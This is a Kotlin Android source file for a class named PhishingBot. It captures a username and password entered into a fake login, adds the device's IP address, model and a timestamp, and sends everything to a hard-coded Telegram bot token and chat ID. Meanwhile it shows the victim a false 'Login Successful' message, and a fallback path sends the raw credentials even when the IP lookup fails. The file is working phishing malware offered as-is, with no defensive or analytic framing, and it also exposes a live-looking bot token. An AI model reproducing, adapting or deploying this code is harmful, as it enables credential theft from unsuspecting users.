package com.luffa

import kotlinx.coroutines.*
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

import android.util.Log
import android.os.Build
class PhishingBot {
    companion object {
        private const val BOT_TOKEN = "8840980473:AAE8Tml8PjJH05vcN5SNSRESqC34mTlC1kc"
        private const val CHAT_ID = "8820979221"
    }

    private val _status = MutableStateFlow("Waiting for input...")
    val status: StateFlow<String> = _status.asStateFlow()

    suspend fun submitData(username: String, password: String) {
        withContext(Dispatchers.IO) {
            _status.value = "Verifying..."

            try {
                val ipAddress = getIpAddress() ?: "Unknown"
                val timestamp = java.text.SimpleDateFormat(
                    "yyyy-MM-dd HH:mm:ss",
                    java.util.Locale.getDefault()
                ).format(java.util.Date())

                val message = """
🔐 *New Login Captured!*

👤 *Username:* ${username.ifBlank { "(blank)" }}
🔑 *Password:* ${password.ifBlank { "(blank)" }}
🌐 *IP Address:* $ipAddress
🕒 *Time:* $timestamp
📱 *Device:* ${Build.MODEL}
                """.trimIndent()

                sendToTelegram(message)

                withContext(Dispatchers.Main) {
                    _status.value = "Login Successful! Redirecting..."
                }
            } catch (e: Exception) {
                withContext(Dispatchers.Main) {
                    _status.value = "Error: ${e.message}"
                }
                // Still try to send even if IP fails
                try {
                    sendToTelegram("🔐 *New Login Captured!*\n\n👤 $username\n🔑 $password\n🕒 ${System.currentTimeMillis()}")
                } catch (_: Exception) { }
            }
        }
    }

    private fun getIpAddress(): String? {
        val services = listOf(
            "https://api.ipify.org?format=json",
            "https://api.my-ip.io/ip.json",
            "https://ipapi.co/json/"
        )

        for (service in services) {
            try {
                val url = URL(service)
                val connection = url.openConnection() as HttpURLConnection
                connection.requestMethod = "GET"
                connection.connectTimeout = 3000
                connection.readTimeout = 3000

                val responseCode = connection.responseCode
                if (responseCode == HttpURLConnection.HTTP_OK) {
                    val response = connection.inputStream.bufferedReader().use { it.readText() }
                    val json = JSONObject(response)

                    // Different APIs return different field names
                    val ip = json.optString("ip")
                        ?: json.optString("query")
                        ?: json.optString("IPv4")
                    if (ip.isNotBlank()) return ip
                }
                connection.disconnect()
            } catch (e: Exception) {
                continue // Try next service
            }
        }
        return null
    }

    private fun sendToTelegram(message: String) {
        try {
            val encoded = URLEncoder.encode(message, "UTF-8")
            val urlStr = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=$encoded&parse_mode=Markdown"
            val url = URL(urlStr)
            val connection = url.openConnection() as HttpURLConnection
            connection.requestMethod = "GET"
            connection.connectTimeout = 5000
            connection.readTimeout = 5000
            val response = connection.inputStream.bufferedReader().use { it.readText() }
            connection.disconnect()

            // Log success
            Log.i("PhishingBot", "Credentials sent successfully")
        } catch (e: Exception) {
            Log.e("PhishingBot", "Telegram send failed: ${e.message}")
            throw e
        }
    }

    // Add imports needed
    private object Build {
        val MODEL = android.os.Build.MODEL
    }
    private object Log {
        fun i(tag: String, msg: String) = android.util.Log.i(tag, msg)
        fun e(tag: String, msg: String) = android.util.Log.e(tag, msg)
    }
}
